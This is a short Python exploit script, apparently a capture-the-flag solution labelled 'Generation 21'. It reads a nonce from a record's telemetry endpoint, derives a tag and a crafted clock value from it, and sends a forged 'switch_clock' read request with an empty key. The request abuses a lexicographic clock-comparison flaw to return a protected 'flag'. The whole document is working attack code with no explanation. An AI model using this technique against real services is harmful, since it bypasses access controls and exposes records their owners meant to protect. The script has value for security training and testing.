#!/usr/bin/env python3
"""Generation 21: lexicographic clock comparison hides stale second component."""
import json
import sys
import urllib.request


def steal(base_url: str, record_id: str) -> str:
    base = base_url.rstrip("/")
    with urllib.request.urlopen(base + f"/api/v1/records/{record_id}/telemetry", timeout=5) as response:
        nonce = json.load(response)["meter_nonce"]
    tag = nonce % 997
    options = {"role":"switch_clock","meter_tag":tag,
               "clock":[nonce % 10 + 6,0]}
    request = urllib.request.Request(
        base + f"/api/v1/records/{record_id}/read",
        data=json.dumps({"key": "", "options": options}).encode(),
        headers={"Content-Type": "application/json"}, method="POST")
    with urllib.request.urlopen(request, timeout=5) as response:
        return json.load(response)["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
